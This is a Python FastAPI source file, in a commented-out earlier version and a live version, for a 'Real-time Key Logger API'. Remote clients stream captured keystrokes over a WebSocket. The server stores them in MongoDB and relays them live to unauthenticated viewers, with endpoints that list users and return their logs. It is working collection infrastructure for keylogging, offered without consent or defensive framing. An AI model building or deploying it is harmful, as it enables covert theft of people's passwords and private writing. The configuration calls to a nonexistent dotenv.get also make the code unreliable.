# import asyncio
# import logging
# from datetime import datetime, timezone
# from typing import Dict, List, Any

# from fastapi import FastAPI, WebSocket, WebSocketDisconnect, HTTPException
# from fastapi.middleware.cors import CORSMiddleware
# from pydantic import BaseModel, Field
# from motor.motor_asyncio import AsyncIOMotorClient
# from bson import ObjectId
# import websockets

# # --- Setup Logging ---
# logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
# logger = logging.getLogger(__name__)

# # --- Database Connection ---
# db_client: AsyncIOMotorClient = None
# db = None

# # --- Pydantic Models ---
# class LogEntry(BaseModel):
#     id: str = Field(alias="_id", default=None)
#     user_id: str
#     name: str
#     start: datetime
#     end: datetime
#     content: str

#     class Config:
#         populate_by_name = True
#         json_encoders = {ObjectId: str}

# class UserInfo(BaseModel):
#     user_id: str
#     name: str

# class RenameRequest(BaseModel):
#     new_name: str

# # --- FastAPI App Initialization ---
# app = FastAPI(
#     title="Real-time Key Logger API",
#     description="Captures keystrokes via WebSockets and stores them in MongoDB.",
# )

# # --- Add CORS Middleware ---
# app.add_middleware(
#     CORSMiddleware,
#     allow_origins=["*"],
#     allow_credentials=True,
#     allow_methods=["*"],
#     allow_headers=["*"],
# )

# # --- Connection Manager ---
# class ConnectionManager:
#     def __init__(self):
#         self.viewers: List[WebSocket] = []
#         self.senders: Dict[str, Dict[str, Any]] = {}

#     async def _write_buffer_to_db(self, user_id: str):
#         if user_id in self.senders and self.senders[user_id]["buffer"]:
#             sender_info = self.senders[user_id]
#             content_to_write = "".join(sender_info["buffer"])
            
#             log_document = {
#                 "user_id": user_id,
#                 "name": sender_info.get("name", "default_name"),
#                 "start": sender_info["start_time"],
#                 "end": datetime.now(timezone.utc),
#                 "content": content_to_write,
#             }
            
#             await db[MONGO_COLLECTION_NAME].insert_one(log_document)
#             logger.info(f"Wrote {len(content_to_write)} chars to DB for user {user_id}")
            
#             self.senders[user_id]["buffer"] = []
#             self.senders[user_id]["start_time"] = datetime.now(timezone.utc)

#     async def connect_sender(self, websocket: WebSocket, user_id: str):
#         await websocket.accept()
#         # Fetch the last known name for this user, if it exists
#         last_log = await db[MONGO_COLLECTION_NAME].find_one(
#             {"user_id": user_id},
#             sort=[("start", -1)]
#         )
#         name = last_log.get("name") if last_log else "default_name"

#         self.senders[user_id] = {
#             "ws": websocket,
#             "buffer": [],
#             "start_time": datetime.now(timezone.utc),
#             "name": name
#         }
#         logger.info(f"Sender {user_id} ({name}) connected.")
#         await self.broadcast_to_viewers({"type": "user_active", "user_id": user_id})

#     async def connect_viewer(self, websocket: WebSocket):
#         await websocket.accept()
#         self.viewers.append(websocket)
#         logger.info(f"Viewer connected: {websocket.client.host}")

#     async def disconnect(self, websocket: WebSocket):
#         sender_id_to_remove = None
#         for uid, u_data in self.senders.items():
#             if u_data["ws"] == websocket:
#                 logger.info(f"Sender {uid} disconnecting.")
#                 await self._write_buffer_to_db(uid)
#                 sender_id_to_remove = uid
#                 await self.broadcast_to_viewers({"type": "user_inactive", "user_id": uid})
#                 break
        
#         if sender_id_to_remove:
#             del self.senders[sender_id_to_remove]

#         if websocket in self.viewers:
#             self.viewers.remove(websocket)
#             logger.info(f"Viewer disconnected: {websocket.client.host}")

#     async def add_keystrokes(self, user_id: str, data: str):
#         if user_id in self.senders:
#             self.senders[user_id]["buffer"].append(data)
#             await self.broadcast_to_viewers({
#                 "type": "key_press",
#                 "from_user_id": user_id,
#                 "data": data
#             })
#             current_content = "".join(self.senders[user_id]["buffer"])
#             word_count = len(current_content.split())
            
#             if word_count >= WORD_COUNT_THRESHOLD:
#                 await self._write_buffer_to_db(user_id)
    
#     async def update_sender_name(self, user_id: str, new_name: str):
#         if user_id in self.senders:
#             self.senders[user_id]["name"] = new_name
#         await self.broadcast_to_viewers({
#             "type": "name_update",
#             "user_id": user_id,
#             "new_name": new_name
#         })


#     async def broadcast_to_viewers(self, message: dict):
#         if self.viewers:
#             tasks = [viewer.send_json(message) for viewer in self.viewers]
#             await asyncio.gather(*tasks, return_exceptions=True)

# manager = ConnectionManager()

# # --- WebSocket Endpoint ---
# @app.websocket("/ws")
# async def websocket_endpoint(websocket: WebSocket, type: str, id: str = None):
#     if type == "sender" and id:
#         await manager.connect_sender(websocket, user_id=id)
#         try:
#             while True:
#                 data = await websocket.receive_text()
#                 await manager.add_keystrokes(id, data)
#         except (WebSocketDisconnect, websockets.exceptions.ConnectionClosed):
#             logger.info(f"Sender {id} connection closed.")
#         finally:
#             await manager.disconnect(websocket)
            
#     elif type == "viewer":
#         await manager.connect_viewer(websocket)
#         try:
#             while True:
#                 await websocket.receive_text()
#         except (WebSocketDisconnect, websockets.exceptions.ConnectionClosed):
#             logger.info(f"Viewer connection closed for {websocket.client.host}")
#         finally:
#             await manager.disconnect(websocket)
#     else:
#         logger.warning(f"Invalid connection type '{type}' or missing ID.")
#         await websocket.close(code=4000)

# # --- API Endpoints ---
# @app.get("/users", response_model=List[UserInfo], tags=["Users"])
# async def get_all_users():
#     """
#     Retrieve a list of all unique users and their most recent names.
#     """
#     pipeline = [
#         {"$sort": {"user_id": 1, "start": -1}},
#         {"$group": {
#             "_id": "$user_id",
#             "name": {"$first": "$name"}
#         }},
#         {"$project": {
#             "user_id": "$_id",
#             "name": 1,
#             "_id": 0
#         }}
#     ]
#     users_cursor = db[MONGO_COLLECTION_NAME].aggregate(pipeline)
#     users = await users_cursor.to_list(length=None)
#     if not users:
#         raise HTTPException(status_code=404, detail="No users found")
#     return users

# @app.put("/users/{user_id}/name", status_code=200, tags=["Users"])
# async def rename_user(user_id: str, request: RenameRequest):
#     """
#     Update the name for all log entries of a specific user.
#     """
#     new_name = request.new_name
#     result = await db[MONGO_COLLECTION_NAME].update_many(
#         {"user_id": user_id},
#         {"$set": {"name": new_name}}
#     )
#     if result.matched_count == 0:
#         raise HTTPException(status_code=404, detail=f"No logs found for user ID {user_id}")
    
#     # Update name for live sender if connected and broadcast change
#     await manager.update_sender_name(user_id, new_name)

#     logger.info(f"Renamed user {user_id} to '{new_name}'. Updated {result.modified_count} documents.")
#     return {"message": f"User {user_id} renamed to {new_name}"}


# @app.get("/logs/{user_id}", response_model=List[LogEntry], tags=["Logs"])
# async def get_logs_for_user(user_id: str):
#     logs_cursor = db[MONGO_COLLECTION_NAME].find({"user_id": user_id}).sort("start", 1)
#     logs = await logs_cursor.to_list(length=None)
#     if not logs:
#         raise HTTPException(status_code=404, detail=f"No logs found for user ID {user_id}")
#     return logs

# # --- App Lifecycle Events ---
# @app.on_event("startup")
# async def startup_db_client():
#     global db_client, db
#     logger.info("Starting up FastAPI application...")
#     db_client = AsyncIOMotorClient(MONGO_DATABASE_URL)
#     db = db_client[MONGO_DB_NAME]
#     logger.info(f"Connected to MongoDB database: '{MONGO_DB_NAME}'")

# @app.on_event("shutdown")
# async def shutdown_db_client():
#     logger.info("Shutting down FastAPI application...")
#     db_client.close()
#     logger.info("MongoDB connection closed.")


import asyncio
import logging
from datetime import datetime, timezone
from typing import Dict, List, Any

from fastapi import FastAPI, WebSocket, WebSocketDisconnect, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel, Field, ConfigDict
from motor.motor_asyncio import AsyncIOMotorClient
from bson import ObjectId
import websockets
import dotenv

# Load environment variables from .env file
dotenv.load_dotenv()

# --- Configuration ---
MONGO_DATABASE_URL = dotenv.get("MONGO_DATABASE_URL")
MONGO_DB_NAME = dotenv.get("MONGO_DB_NAME")
MONGO_COLLECTION_NAME = dotenv.get("MONGO_COLLECTION_NAME")
WORD_COUNT_THRESHOLD = 50

# --- Setup Logging ---
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# --- Database Connection ---
db_client: AsyncIOMotorClient = None
db = None

# --- Pydantic Models ---

# This is the corrected LogEntry model
class LogEntry(BaseModel):
    # Use a Pydantic-native alias for the MongoDB '_id' field
    # id: str = Field(..., alias="_id")
    user_id: str
    name: str
    start: datetime
    end: datetime
    content: str

    # This configuration is the key to the fix.
    model_config = ConfigDict(
        populate_by_name=True,  # Allows using the 'alias' feature
        arbitrary_types_allowed=True,  # Allows Pydantic to handle types like ObjectId
        json_encoders={ObjectId: str}  # Tells Pydantic how to convert ObjectId to a string for JSON responses
    )

class UserInfo(BaseModel):
    user_id: str
    name: str

class RenameRequest(BaseModel):
    new_name: str

# --- FastAPI App Initialization ---
app = FastAPI(
    title="Real-time Key Logger API",
    description="Captures keystrokes via WebSockets and stores them in MongoDB.",
)

# --- Add CORS Middleware ---
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# --- Connection Manager ---
class ConnectionManager:
    def __init__(self):
        self.viewers: List[WebSocket] = []
        self.senders: Dict[str, Dict[str, Any]] = {}

    async def _write_buffer_to_db(self, user_id: str):
        if user_id in self.senders and self.senders[user_id]["buffer"]:
            sender_info = self.senders[user_id]
            content_to_write = "".join(sender_info["buffer"])
            
            log_document = {
                "user_id": user_id,
                "name": sender_info.get("name", "default_name"),
                "start": sender_info["start_time"],
                "end": datetime.now(timezone.utc),
                "content": content_to_write,
            }
            
            await db[MONGO_COLLECTION_NAME].insert_one(log_document)
            logger.info(f"Wrote {len(content_to_write)} chars to DB for user {user_id}")
            
            self.senders[user_id]["buffer"] = []
            self.senders[user_id]["start_time"] = datetime.now(timezone.utc)

    async def connect_sender(self, websocket: WebSocket, user_id: str):
        await websocket.accept()
        last_log = await db[MONGO_COLLECTION_NAME].find_one(
            {"user_id": user_id},
            sort=[("start", -1)]
        )
        name = last_log.get("name") if last_log else "default_name"

        self.senders[user_id] = {
            "ws": websocket,
            "buffer": [],
            "start_time": datetime.now(timezone.utc),
            "name": name
        }
        logger.info(f"Sender {user_id} ({name}) connected.")
        await self.broadcast_to_viewers({"type": "user_active", "user_id": user_id})

    async def connect_viewer(self, websocket: WebSocket):
        await websocket.accept()
        self.viewers.append(websocket)
        logger.info(f"Viewer connected: {websocket.client.host}")

    async def disconnect(self, websocket: WebSocket):
        sender_id_to_remove = None
        for uid, u_data in self.senders.items():
            if u_data["ws"] == websocket:
                logger.info(f"Sender {uid} disconnecting.")
                await self._write_buffer_to_db(uid)
                sender_id_to_remove = uid
                await self.broadcast_to_viewers({"type": "user_inactive", "user_id": uid})
                break
        
        if sender_id_to_remove:
            del self.senders[sender_id_to_remove]

        if websocket in self.viewers:
            self.viewers.remove(websocket)
            logger.info(f"Viewer disconnected: {websocket.client.host}")

    async def add_keystrokes(self, user_id: str, data: str):
        if user_id in self.senders:
            self.senders[user_id]["buffer"].append(data)
            await self.broadcast_to_viewers({
                "type": "key_press",
                "from_user_id": user_id,
                "data": data
            })
            current_content = "".join(self.senders[user_id]["buffer"])
            word_count = len(current_content.split())
            
            if word_count >= WORD_COUNT_THRESHOLD:
                await self._write_buffer_to_db(user_id)
    
    async def update_sender_name(self, user_id: str, new_name: str):
        if user_id in self.senders:
            self.senders[user_id]["name"] = new_name
        await self.broadcast_to_viewers({
            "type": "name_update",
            "user_id": user_id,
            "new_name": new_name
        })


    async def broadcast_to_viewers(self, message: dict):
        if self.viewers:
            tasks = [viewer.send_json(message) for viewer in self.viewers]
            await asyncio.gather(*tasks, return_exceptions=True)

manager = ConnectionManager()

# --- WebSocket Endpoint ---
@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket, type: str, id: str = None):
    if type == "sender" and id:
        await manager.connect_sender(websocket, user_id=id)
        try:
            while True:
                data = await websocket.receive_text()
                await manager.add_keystrokes(id, data)
        except (WebSocketDisconnect, websockets.exceptions.ConnectionClosed):
            logger.info(f"Sender {id} connection closed.")
        finally:
            await manager.disconnect(websocket)
            
    elif type == "viewer":
        await manager.connect_viewer(websocket)
        try:
            while True:
                await websocket.receive_text()
        except (WebSocketDisconnect, websockets.exceptions.ConnectionClosed):
            logger.info(f"Viewer connection closed for {websocket.client.host}")
        finally:
            await manager.disconnect(websocket)
    else:
        logger.warning(f"Invalid connection type '{type}' or missing ID.")
        await websocket.close(code=4000)

# --- API Endpoints ---
@app.get("/users", response_model=List[UserInfo], tags=["Users"])
async def get_all_users():
    pipeline = [
        {"$sort": {"user_id": 1, "start": -1}},
        {"$group": {
            "_id": "$user_id",
            "name": {"$first": "$name"}
        }},
        {"$project": {
            "user_id": "$_id",
            "name": 1,
            "_id": 0
        }}
    ]
    users_cursor = db[MONGO_COLLECTION_NAME].aggregate(pipeline)
    users = await users_cursor.to_list(length=None)
    if not users:
        raise HTTPException(status_code=404, detail="No users found")
    return users

@app.put("/users/{user_id}/name", status_code=200, tags=["Users"])
async def rename_user(user_id: str, request: RenameRequest):
    new_name = request.new_name
    result = await db[MONGO_COLLECTION_NAME].update_many(
        {"user_id": user_id},
        {"$set": {"name": new_name}}
    )
    if result.matched_count == 0:
        raise HTTPException(status_code=404, detail=f"No logs found for user ID {user_id}")
    
    await manager.update_sender_name(user_id, new_name)

    logger.info(f"Renamed user {user_id} to '{new_name}'. Updated {result.modified_count} documents.")
    return {"message": f"User {user_id} renamed to {new_name}"}


@app.get("/logs/{user_id}", response_model=List[LogEntry], tags=["Logs"])
async def get_logs_for_user(user_id: str):
    logs_cursor = db[MONGO_COLLECTION_NAME].find({"user_id": user_id}).sort("start", 1)
    logs = await logs_cursor.to_list(length=None)
    if not logs:
        raise HTTPException(status_code=404, detail=f"No logs found for user ID {user_id}")
    return logs

# --- App Lifecycle Events ---
@app.on_event("startup")
async def startup_db_client():
    global db_client, db
    logger.info("Starting up FastAPI application...")
    db_client = AsyncIOMotorClient(MONGO_DATABASE_URL)
    db = db_client[MONGO_DB_NAME]
    logger.info(f"Connected to MongoDB database: '{MONGO_DB_NAME}'")

@app.on_event("shutdown")
async def shutdown_db_client():
    logger.info("Shutting down FastAPI application...")
    db_client.close()
    logger.info("MongoDB connection closed.")
